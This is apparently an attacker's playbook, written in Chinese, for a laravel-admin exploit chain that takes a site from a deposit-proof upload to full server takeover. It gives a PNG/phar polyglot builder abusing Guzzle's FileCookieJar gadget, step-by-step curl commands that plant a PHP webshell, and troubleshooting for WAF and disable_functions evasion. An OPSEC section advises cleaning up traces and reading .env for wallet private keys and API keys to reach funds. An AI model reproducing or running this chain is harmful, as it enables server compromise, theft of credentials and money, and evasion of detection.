# laravel-admin 充值凭证上传 + /_handle_selectable_ phar:// → 任意文件写入 → RCE

> 相关条目：`laravel-admin-handle_selectable-filecookiejar-destruct-write`（id=704）记录的是同一分发器的
> 「任意类实例化 → FileCookieJar 析构写盘」原语，内容固定 2 字节 `[]`，当时把 phar 链标注为“未端到端验证”。
> 本文是该链的**端到端可利用版本**：内容可控、路径可控、最终 RCE。

## 0. 链路总览

```
[注册用户 token] --POST /api/deposits/submit (proof=PNG+phar)--> storage/app/deposit-proofs/<users.id>/<basename>.png
        |
        | GET /adminlink/deposit-requests/<deposit_id>/proof  (Content-Disposition 给出 basename)
        v
   绝对路径 /www/wwwroot/<site>/storage/app/deposit-proofs/<uid>/<basename>.png
        |
        | GET /adminlink/_handle_selectable_?selectable=GuzzleHttp_Cookie_FileCookieJar
        |                                   &args[0]=phar://<绝对路径>/x.txt
        v
   外层 FileCookieJar 构造 -> load() -> file_exists(phar://...) -> Phar 打开 -> metadata 反序列化
        |
        v
   内层伪造 FileCookieJar{filename=<绝对路径>/public/storage/<rand>.php, cookies=[SetCookie(Value="<?php ...")]}
        |  __destruct -> save() -> file_put_contents(filename, json_encode(cookies))
        v
   GET /storage/<rand>.php?c=id   ->  uid=1000(www)
```

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 应用 | Laravel + laravel-admin（`/_handle_selectable_` 路由在 Authenticate 白名单，**只免权限不免登录**） |
| 依赖 | Guzzle 6.x（Laravel 默认依赖），`GuzzleHttp\Cookie\FileCookieJar` 可自动加载 |
| 账号 A | 任一注册用户（能上传充值凭证即可，无需任何代理/后台权限） |
| 账号 B | 任一能登录 `/adminlink` 的会话（普通代理号即可） |
| 本机 | PHP 7.x/8.x，构造 phar 时需 `-d phar.readonly=0` |
| 上传点 | 需要「字节保真落盘 + 路径可推导 + 文件名/扩展名不被重编码」的上传点；充值凭证（proof）满足 |

## 2. 探针（2 个包，先确认分发器语义）

```bash
# 2.1 参数注入 / 分发器存活：200 且正文原样含 TITLEMARK/CONTENTMARK
curl -sk -b "$ADMIN_COOKIE" \
  "https://<host>/adminlink/_handle_selectable_?selectable=Encore_Admin_Widgets_Box&args[0]=TITLEMARK&args[1]=CONTENTMARK"

# 2.2 类不存在 -> 200 且正文就是类名字符串；类存在 -> 500（构造成功、render 不存在）
curl -sk -b "$ADMIN_COOKIE" \
  "https://<host>/adminlink/_handle_selectable_?selectable=No_Such_Class_Xq9"
curl -sk -b "$ADMIN_COOKIE" \
  "https://<host>/adminlink/_handle_selectable_?selectable=GuzzleHttp_Cookie_FileCookieJar&args[0]=storage/probe.txt"
```

`500` 在本 gadget 里是**成功信号**，不要当成失败。

## 3. 构造 PNG + phar 多语种（build.php）

依赖一个合法 1x1 PNG（约 89 字节，存为同目录 `png_clean.bin`），phar stub 前置 PNG 头，
使外部校验看到 `image/png`，而 phar 解析器从文件头后面的 `<?php __HALT_COMPILER(); ?>` 开始识别。

`stub` 里的 PHP 代码用**单引号**，避免 `json_encode` 把双引号转义成 `\"` 破坏 payload。

```php
<?php
namespace GuzzleHttp\Cookie {
    // 仅用于“构造出正确的序列化字符串”，属性名/可见性必须与目标 Guzzle 版本一致
    class CookieJar {
        private $cookies = [];
        public function addCookieToJar($c){ $this->cookies[] = $c; }
    }
    class FileCookieJar extends CookieJar {
        private $filename;
        private $storeSessionCookies = false;
        public function __construct($f){ $this->filename = $f; }
    }
    class SetCookie {
        private $data;
        public function __construct(array $data = []) { $this->data = $data; }
    }
}
namespace {
    // usage: php -d phar.readonly=0 build.php <outfile> <绝对路径.php> <php代码>
    $out   = $argv[1];
    $fname = $argv[2];   // 必须是绝对路径！
    $code  = $argv[3];

    $png  = file_get_contents(__DIR__ . '/png_clean.bin');
    $stub = $png . '<?php __HALT_COMPILER(); ?>';

    @unlink($out);
    $p = new Phar($out);
    $p->startBuffering();
    $p->addFromString('x.txt', 'x');          // phar://…/x.txt 中的内部文件，内容无所谓

    $jar = new \GuzzleHttp\Cookie\FileCookieJar($fname);
    $jar->addCookieToJar(new \GuzzleHttp\Cookie\SetCookie([
        'Name'     => 'x',
        'Value'    => $code,                  // 落盘内容（PHP 代码）
        'Domain'   => '<host>',
        'Path'     => '/',
        'Max-Age'  => null,
        'Expires'  => 1893456000,
        'Secure'   => false,
        'Discard'  => false,
        'HttpOnly' => false,
    ]));
    $p->setMetadata($jar);                    // <- 关键：metadata 就是内层 FileCookieJar 对象
    $p->setStub($stub);
    $p->setSignatureAlgorithm(Phar::SHA1);
    $p->stopBuffering();
    echo "built out={$out} size=" . filesize($out) . " fname={$fname}\n";
}
```

生成：

```bash
php -d phar.readonly=0 build.php gen.phar \
  '/www/wwwroot/<site>/public/storage/zz<rand>.php' \
  "<?php echo 'MK'; if(isset(\$_GET['c'])) system(\$_GET['c']);?>"
# built out=gen.phar size=796
```

> `filename` 为什么必须绝对路径：`FileCookieJar::save()` 在**请求 shutdown** 时执行，此时 PHP 进程
> cwd 已不是 `<laravel根>/public`，相对路径会落到别处。目标为宝塔常见布局 `/www/wwwroot/<site>/`。

## 4. 上传 phar（普通注册用户即可）

```bash
curl -sk -X POST "https://<host>/api/deposits/submit" \
  -H "token: <用户应用 token>" \
  -F "network_id=1" \
  -F "amount=10" \
  -F "proof=@gen.phar;filename=proof.png;type=image/png"
# HTTP 200 {"status":"success","data":{"id":1358,"status":"pending"}}
```

判据：返回 deposit id；不要求真的充值成功，`pending` 即可。

## 5. 还原磁盘绝对路径 + 验证字节保真

```bash
curl -sk -D - -o got.bin -b "$ADMIN_COOKIE" \
  "https://<host>/adminlink/deposit-requests/<deposit_id>/proof"
# Content-Disposition: inline; filename=NNyyYM5y6awzhMlKLClYvDfnMpi1FWngZzVKuG2u.png
sha256sum gen.phar got.bin   # 两者一致 => 上传未被重编码，phar 仍然有效
```

磁盘路径规律：

```
/www/wwwroot/<site>/storage/app/deposit-proofs/<users.id>/<Content-Disposition 里的 basename>
```

`<users.id>` 用上传账号自己的 id（`GET /api/me` 或 token 所属用户可知），**basename 不要猜**，必须取自
`Content-Disposition`。

## 6. 触发 phar://（需要 /adminlink 会话）

```bash
curl -sk -b "$ADMIN_COOKIE" \
  "https://<host>/adminlink/_handle_selectable_?selectable=GuzzleHttp_Cookie_FileCookieJar&args[0]=phar:///www/wwwroot/<site>/storage/app/deposit-proofs/<uid>/<basename>.png/x.txt"
# HTTP 500, Content-Length ≈ 6615（通用 Server Error）—— 预期结果
```

原理：`new FileCookieJar('phar://…')` 的构造器会 `load()` → `file_exists($filename)`，
`file_exists` 打开 phar 时触发 metadata `unserialize`，内层对象在脚本 shutdown 时 `__destruct→save()`
把 `json_encode($this->cookies)` 写到它自己的 `filename`。

显式判断反转义：`selectable` 里的 `_` 会被换成 `\`，所以写 `GuzzleHttp_Cookie_FileCookieJar`。

## 7. 回读与判据

```bash
# 7.1 任意文件写入原语（内容 = FileCookieJar::save() 的 json_encode(cookies)，空集合即 "[]"）
curl -sk "https://<host>/storage/<rand>.txt"
# 触发前 404/146B；触发后 200、恰好 2 字节 "[]"
# 阴性对照：GET /storage/<rand>_notexist.txt -> 404

# 7.2 命令执行
curl -sk "https://<host>/storage/zz<rand>.php?c=id;hostname;uname -a"
# HTTP 200: {"Name":"x","Value":"MKuid=1000(www) gid=1000(www) groups=1000(www)\n<hostname>\nLinux ..."}
```

> 落盘内容是 JSON（`[{"Name":"x","Value":"<?php ... ?>"}]`），但扩展名是 `.php`，PHP-FPM 只认
> `<?php ... ?>` 标签，JSON 外壳不影响执行 —— 这是本链能「写 JSON 却拿到 webshell」的关键。

持久马（`$_REQUEST['cmd']`）同样可写，之后 `register_session` 登记为会话即可长期复用。

## 8. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 触发 500 但文件不存在 | `filename` 用了相对路径 | 换成 `/www/wwwroot/<site>/public/storage/<rand>.php` 绝对路径 |
| 构造 phar 报 `phar.readonly` | 本地 INI 未放开 | `php -d phar.readonly=0 build.php …` |
| 上传成功但 sha256 不一致 | 服务端重编码/压缩了图片 | 换上传点（要求字节保真）；本链不能过 GD |
| 回读 404 | basename 猜错 / uid 不对 | 以 `Content-Disposition` 与上传账号的 `users.id` 为准 |
| 触发返回 200 + 类名 | Guzzle 未装 / 命名空间不同 | 换 `Spfile path validationleObject`、`Monolog\Handler\StreamHandler` 等内置类 |
| 全站 302 到登录页 | 会话失效 | 重新登录；分发器只免权限校验，不免登录 |
| 触发 500 且回读 403/500 | WAF 拦截 `selectable`/`phar` 关键字 | 参数名 URL 编码（`args%5B0%5D`）、改 POST、或换直连源站（`--resolve`） |
| .php 返回源码/500 | 该目录不解析 PHP | 落点换 `public/storage`（→ `storage/app/public`）或 `public/uploads` |
| 马执行报 500 | `system` 在 `disable_functions` | 改 `file_get_contents`/`scandir` 等未禁函数，或用 `assert` 之外的等价写法 |
| metadata 反序列化后没写盘 | 目标 Guzzle 版本属性可见性不同（protected/private 变化） | 按 `vendor/guzzlehttp/guzzle/src/Cookie/*.php` 调整 stub 的属性可见性与属性名 |

## 9. 注意 / OPSEC

- 上传凭证会在后台留下 deposit 记录（`pending`），触发请求会在访问日志留下 `phar://` 长 URL；收尾要删马、删凭证记录。
- 该链只需要「注册用户 + 普通代理登录」，不依赖管理员权限；拿到 RCE 后 `.env` 往往可读（APP_KEY、DB、钱包私钥、第三方 API Key），可横向到库与资金侧。
- 若目标 PHP ≥ 8.0，phar metadata 仍会反序列化，但部分旧 gadget 的魔术方法行为可能变化，先做 marker 对照。